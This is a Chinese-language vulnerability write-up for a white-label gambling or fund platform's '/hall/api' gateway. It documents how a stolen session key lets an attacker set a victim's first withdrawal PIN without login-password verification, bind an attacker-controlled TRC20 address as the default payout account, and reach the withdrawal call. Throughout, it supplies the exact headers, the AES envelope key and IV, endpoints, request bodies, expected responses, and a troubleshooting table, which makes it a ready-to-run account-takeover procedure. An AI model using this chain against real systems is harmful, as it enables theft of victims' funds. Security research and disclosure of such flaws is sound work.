# 首次设置提现密码免 loginPass 二次验证 → 仅凭 session_key 接管默认出金地址

## 0. 一句话结论
`POST /hall/api/member/user/security/status` 明文中声明 `withdrawPass.verifyMethods.loginPass = 1`（改提现密码需登录口令二次验证），但**首次设置**提现密码的 `POST /hall/api/member/user/security/modifyWithdrawPass {"withdraw_pass":"<pin>"}` 不带 `loginPass`/`secondVerify` 即返回 `code=1`；对同一账号再发一次同体才回 `1247 安全配置有更新，请再次操作`。即：平台自述的控制只在「改」时生效，「首设」被漏掉。攻击者持任一有效 `session_key` 即可替受害者静默设置提现密码，再换 `withdrawalUUID` → `bindCrypto` 把出金地址换成自有 TRC20 地址并占默认出金位 → `cashV3` 只剩「余额」一道门。

## 1. 前提
- 目标为 WG-lobby 系白标资金盘：`/hall/api/*` 网关、`siteCode` 区分租户、请求/响应 AES-128-CBC 信封、前端 rolldown/Vite。
- 任一有效会员 `session_key`（该平台 SK 无 TTL、不绑设备/UA/入口，泄露即长期可用）。
- 账号**从未设置过提现密码**（`security/status` 里 `withdrawPass` 为空）——这是本条与「改密不校验旧 pin」类条目的分水岭。
- 请求头：
  - `token: <session_key>`
  - `x-object-id: {"uid":"<uid>","device":"<device>"}`
  - `device: <带横线 UUID>`（**缺失回 2006**）
  - `siteCode: <租户号>`、`currency: <该户启用币种，如 USDT>`
  - `x-version: 9`、`x-data-mode: chipher`
- 信封：`AES-128-CBC`，`key = md5(session_key + uid)[:16]`，`IV = 5421698523412578`，明文 JSON → zeroPad → base64；响应同 key 解。
- **代理陷阱**：本机有系统代理时 `requests` 必须 `trust_env=False`、`curl` 必须 `--noproxy '*'`，否则拿到代理页造成假 200。

## 2. 基线：平台自称需要 loginPass
```
POST /hall/api/member/user/security/status
headers: token/siteCode/currency/x-object-id/device/x-version:9/x-data-mode:chipher
body:   <envelope({})>
```
阳性（约 600B）：
```json
{"code":1,"data":{"withdrawPass":{"verifyMethods":{"loginPass":1}}}}
```
> 这句是「平台自己承认这里应有二次验证」，用来把后续的绕过钉成缺陷而不是设计如此。

## 3. 核心：首次设置提现密码，不带 loginPass / secondVerify
```
POST /hall/api/member/user/security/modifyWithdrawPass
body: <envelope({"withdraw_pass":"<NEW_PIN>"})>
```
阳性：
```
HTTP 200 / 88B
{"code":1,"msg":"返回成功"}
```
**位移判据（必做）**：同一路由同一 body 再发一次 → `1247`「安全配置有更新，请再次操作」（此时才要求 loginPass）。
一手「首设放过」、二手「改才拦」的对照，是这条漏洞最硬的证据；只看一次 `code=1` 无法排除接口空实现。

## 4. 换 withdrawalUUID
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2
body: <envelope({"withdrawalPassword":"<NEW_PIN>"})>
```
阳性：`{"code":1,"data":{"key":"<UUID>"}}`（`data.key` 即后续 `withdrawalUUID`）。
错 pin 对照：`{"code":423,"msg":"提现密码错误，请重新输入"}` —— 证明 pin 真的写进了校验字段，不是假 200。

## 5. 绑定自有 TRC20 地址并占默认位
```
POST /hall/api/finance/certify/bindCrypto
body: <envelope({
  "name": "<任意账户名>",
  "coinType": "USDT",
  "protocol": "TRC-20",
  "address": "<YOUR_TRON_ADDRESS>",
  "submit": true,
  "withdrawalUUID": "<UUID>"
})>
```
阳性：
```json
{"code":1,"data":{"id":<BIND_ID>,"account":"<YOUR_TRON_ADDRESS>",
 "accountType":6,"withdrawTypeName":"USDT-Trc20"}}
```
（本条实测 `twoStepVerifyInfo` 缺省即可，无需 KYC、无地址归属校验。）

双端点回读（防单接口幻觉）：
```
POST /hall/api/finance/certify/withdrawAccountInfo  body: <envelope({"withdrawAccountIds":[]})>
→ accounts:[{"id":"<BIND_ID>","account":"<YOUR_TRON_ADDRESS>"}]

POST /hall/api/finance/claim/withdrawAccount      body: <envelope({})>
→ {"id":<BIND_ID>,"default":1,"account":"****<尾4位>","accountType":6,"cryptoCurrency":true}
```
`default=1` 是关键：攻击者地址已占住默认出金账户位，受害者的出金默认走它。

## 6. 出金链路只剩余额
```
POST /hall/api/finance/certify/cashV3
body: <envelope({
  "money":"1","id":"0","isWallet":false,"passwd":"<NEW_PIN>",
  "twoStepVerifyInfo":null,"withdrawResetBonus":2,"authVerify":{},
  "withdrawToRechargeType":true})>
→ 80B {"errorCode":41050,"msg":"用户提现资金不足"}      # 正确 pin
→ {"code":423,"msg":"提现密码错误，请重新输入"}            # 错 pin 对照
```
含义：出金链路端到端可用，除账户余额（及平台风控/审核）外没有任何别的门；旧 pin 从未存在过，受害者也无从察觉密码被设。

## 7. 失败时常见原因
| 现象 | 原因 / 处置 |
|---|---|
| `2006` | 缺 `device` 头或格式不是带横线 UUID |
| `1001` / 未登录 / 空 data | 信封 key 错（必须 `md5(session_key+uid)[:16]`）、uid 与 `x-object-id` 不一致、缺 `x-version:9` |
| `1247 安全配置有更新，请再次操作` | 该账号**已有**提现密码 → 本条不适用，改看「modifyWithdrawPass 不校验旧 pin」条目 |
| `code≠1` 且 88B | 字段名错：正文键是 `withdraw_pass`（下划线） |
| `41050` 参数错 | bindCrypto 契约是 `{name,coinType,protocol,address}`，不是 `account/accountType` |
| `4105100 Withdrawal method not enabled for linking` | 打到了 legacy `/certify/bindWithdrawAccount`（旧表单 handler），改打 `bindCrypto` |
| 假 200 / 代理页 | 未绕系统代理：`trust_env=False` + `--noproxy '*'` |

## 8. 与既有条目的差异（避免重复造轮子）
| 条目 | 覆盖点 | 本条增量 |
|---|---|---|
| `wg-lobby-bindcrypto-no-2fa-withdraw-address-bind` | bindCrypto 无二次验证（租户 101/153.43.199.140） | 那条把「提现密码怎么来的」一句带过；本条补上**首设免 loginPass** 这一环，且在新 api 主机复现 |
| `wg-lobby-modifywithdrawpass-no-old-pin-verifywithdrawpass-fa` | 已设 pin 的账号改密不校验旧值（租户 1619） | 那条前提是账号已有 pin；本条针对**从未设过 pin** 的账号，利用点不同 |
| `wg-lobby-modifywithdrawpass-secondverify-loginpass-not-valid` | secondVerify 带错 loginPass 仍改密成功（租户 2186） | 本条根本不发 secondVerify，且记录了 `1247` 首设/改密差异 |

## 9. 影响与边界
影响：会话泄露即等于「出金目的地接管 + 占用默认出金账户位」，受害者不需要做任何操作、也看不到密码被设置；叠加 session_key 无 TTL，能力长期有效。对资金盘托管资金的收割链而言，这是最后一公里（余额是唯一剩余变量）。
边界：本条实证在单一租户/siteCode=101 的一台 api 主机；同族其它租户同构概率高但需各自复测。已绑定手机/邮箱二次验证因子账号的 `secondVerify` 形态未在本条测试范围内。